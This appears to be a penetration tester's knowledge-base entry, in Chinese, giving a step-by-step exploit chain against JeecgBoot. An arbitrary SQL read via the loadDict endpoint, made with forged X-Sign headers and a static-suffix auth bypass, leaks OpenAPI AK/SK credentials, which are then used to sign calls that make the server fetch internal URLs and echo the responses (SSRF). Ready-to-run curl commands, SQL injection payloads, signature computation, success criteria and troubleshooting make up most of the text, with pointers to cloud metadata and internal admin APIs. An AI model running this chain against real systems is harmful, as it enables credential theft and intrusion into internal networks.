# JeecgBoot /openapi/call/{path} 签名代调 SSRF（AK/SK 来自 open_api_auth）

## 一句话
JeecgBoot OpenAPI 网关的 `/jeecgboot/openapi/call/{path}` 在 Shiro anon 名单内，鉴权只靠
`appkey` + `timestamp` + `signature = md5(ak + sk + timestamp)`；而 ak/sk、授权关系、目标 URL
全部来自库表。只要能通过 `/sys/dict/loadDict` 任意 SQL 读取拿到一组有效 AK/SK 及其授权记录，
就能让服务端按 `open_api.origin_url` **真实发起 GET，并把状态码与完整响应体回显**在业务错误消息里
→ 受限内网 SSRF / 内网探测。

## 与已有条目的关系（不冲突，互补）
- kb `jeecg-openapi-call-closed-oracle`（negative）：**零凭据**打 `/openapi/call/**` 恒回 Spring 默认 500。
  根因是 `ApiAuthFilter.doFilter` 先 `findOpenApi()`，行不存在时 NPE，fail-closed。
  该结论**只在拿不到 AK/SK、或 open_api 行不存在时**成立。
- 本条（positive）：凭证来自 `loadDict` 任意 SQL 读取（`open_api_auth`），授权链来自
  `open_api_permission`，目标来自 `open_api` → 同一个端点重新打开。

## 前置条件
1. JeecgBoot 3.x / Pro 3.9.x；网关前缀多为 `/jeecgboot`
   （从匿名 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取；猜 `/jeecg-boot` 会落到 SPA 兜底）。
2. 目标命中任意 SQL 读取（见 kb `jeecgboot-pro-3.9.3-loaddict-dictcode-任意sql读取-xsign-静态后缀`）：
   `loadDict/{dictCode}` 第 4 段原样拼进 WHERE；末尾 `.pdf`/`.js` 命中 Shiro 静态后缀 anon；
   X-Sign 盐在前端匿名 JS 里，可离线复算。
3. 库中三表连成有效授权：
   - `open_api_auth`：`ak` / `sk` / `id`
   - `open_api_permission`：`api_auth_id`（= auth id）→ `api_id`（= 调用的 path）
   - `open_api`：`request_url`（= api_id）、`origin_url`（= 服务端真正去请求的 URL）
4. 服务端到 origin_url 的内网可达性（SSRF 本体）。

## 步骤

### 0. 先备好 loadDict 的 X-Sign 算法
```text
salt = 从 GET /js/signMd5Utils-<hash>.js 里抓的长常量
sign = MD5( JSON.stringify( sortAsc( merge(parseQuery(url), pathParams, body) ) ) + salt ).toUpperCase()
头：X-Sign: <sign>  X-TIMESTAMP: <13 位毫秒>  X-Version: v3
GET 无 query/body 时参与签名的只有 {"x-path-variable":"<dictCode 明文>"}
```
签名输入要与服务端收到的路径段一致：先按明文算；若回
`{"code":500,"message":"Sign签名校验失败，请求参数不完整！"}`，再试对 `%20` 编码后的原文算。
URL 里的空格写 `%20`。

### 1. 读 AK/SK
```bash
H='https://<HOST>'; P='/jeecgboot'
DC='open_api_auth,ak,id,1=1 ORDER BY @x.pdf'   # 4th 段：1=1 ORDER BY @x.pdf（合法 SQL + 天然 anon 后缀）
curl -sk --noproxy '*' "$H$P/sys/dict/loadDict/$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=","))' "$DC")" \
  -H "X-Sign: <自算>" -H "X-TIMESTAMP: $(date +%s%3N)" -H 'X-Version: v3'
# → 200 {"code":0,"result":[{"text":"ak-XXXX","value":"<AUTH_ID>"}, ...]}   （多组时逐个试）
```
`sk` 同理换列名 `sk` 取（或用其它列名组合）。**正文不回填真实值。**

### 2. 读授权关系（AK 被允许调哪个 path）
```bash
DC="open_api_permission,api_id,api_auth_id,api_auth_id = '<AUTH_ID>' ORDER BY @x.pdf"
# → {"result":[{"text":"<API_ID>","value":"<AUTH_ID>"}]}
#   部分版本列序相反，看 text/value 哪个像 path
```

### 3. 读目标 URL（服务端会去哪）
```bash
DC="open_api,origin_url,request_url,request_url = '<API_ID>' ORDER BY @x.pdf"
# → {"result":[{"text":"http://<INTERNAL_HOST>:8080/","value":"<API_ID>"}]}
```

### 4. 签名代调（核心一发）
```bash
AK='ak-<REDACTED>'; SK='<REDACTED>'
TS=$(date +%s%3N)
SIG=$(printf '%s' "${AK}${SK}${TS}" | md5sum | cut -d' ' -f1)
curl -sk --noproxy '*' "$H$P/openapi/call/<API_ID>" \
  -H "appkey: $AK" -H "timestamp: $TS" -H "signature: $SIG"
```
时间戳必须是 13 位毫秒且与当前时间差 <5 分钟；签名是小写 md5 十六进制（部分分支要求大写，报签名错时两种都试）。

## 判据
```json
HTTP 200
{"code":500,
 "message":"操作失败，404  on GET request for \"http://<INTERNAL_HOST>:8080/\": \"<!doctype html>...HTTP Status 404 – Not Found...</html>\"",
 "result":null,"success":false}
```
`message` 里出现 `on GET request for "<URL>"` 且引号内是目标的完整响应体 ⇒
① 签名与权限门通过；② 服务端真实出站；③ 内网主机/端口可达且响应可读。SSRF 成立。

## 反假阳性对照（必做）
1. **换非预期 appkey / 去掉 signature** → 通用 Spring 500（无业务 message）⇒ 门是真的在生效，
   排除"任意请求都回显"。
2. **同一 AK + 已授权但 origin 指向云元数据**（如 `http://100.100.100.200/latest/user-data`）
   → `{"code":500,"message":"操作失败，null"}` ⇒ 回显依赖目标响应体非空，别只看 message 有无。
3. **`?x=1`、`X_GATEWAY_BASE_PATH` 等头不改变最终 URL** ⇒ 目标是库记录决定的，属"受限 SSRF"，
   不能任意指定 URL；先查 `open_api` 全表再挑记录。
4. Druid `sql.json`/`weburi.json` 里应能看到
   `open_api_auth(ak=?) → open_api(request_url=?) → open_api_permission(api_auth_id=?)`
   三段实时查询，可作为"确实过了验签"的旁证。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 通用 Spring 500，长度 = 116 + len(path) | 该 `request_url` 在 `open_api` 表不存在 → Filter 层 NPE fail-closed |
| `appkey为空 / signature为空 / timastamp时间戳为空/不合法 / signature签名已过期` | 头缺失或时间戳格式/时差问题 |
| `appkey错误 / signature签名错误 / 不存在认证信息 / 该appKey非预期当前接口` | AK/SK 错、签名输入错，或该 auth 未被授权到此 api |
| `操作失败，null` | 出站成功但响应体为空（元数据无内容、目标返回空） |
| 连接超时/拒绝文案 | 内网不可达，或 origin_url 端口错误（本身也是端口 oracle） |
| loadDict 回 401/93B「token为空!」 | 路径末尾没带 `.pdf/.js`，或前缀猜错 |
| 200 但是 HTML 页面 | 本机挂系统代理被 mitm 了 → `curl --noproxy '*'`、`requests trust_env=False` |

## 影响与延伸
- 定级 High：内网访问 + 响应体回显，可对 10/8、172.16/12、127.0.0.1 做路径与端口探测。
- 延伸（本轮**未验证**，仅作方向）：若库中存在指向
  `http://127.0.0.1:8080/jeecg-boot/sys/user/getUserInfo` 之类的内部管理接口且授权给同一 AK，
  服务端会带自身身份 token 转发，可能读到后台业务数据。用前先 `open_api` 全表枚举。
- 取数纪律：只读、只取必要样本，不导出用户数据。

## 取证记录
2026-11-18 UTC，执行机零 Cookie，`curl -sk --noproxy '*' --http1.1` 直连目标，串行 ≥2.7s；
阳性一发回显内网 Tomcat 404 页（590B）；对照两发（错误 appkey、云元数据 origin）均为阴性/通用错误。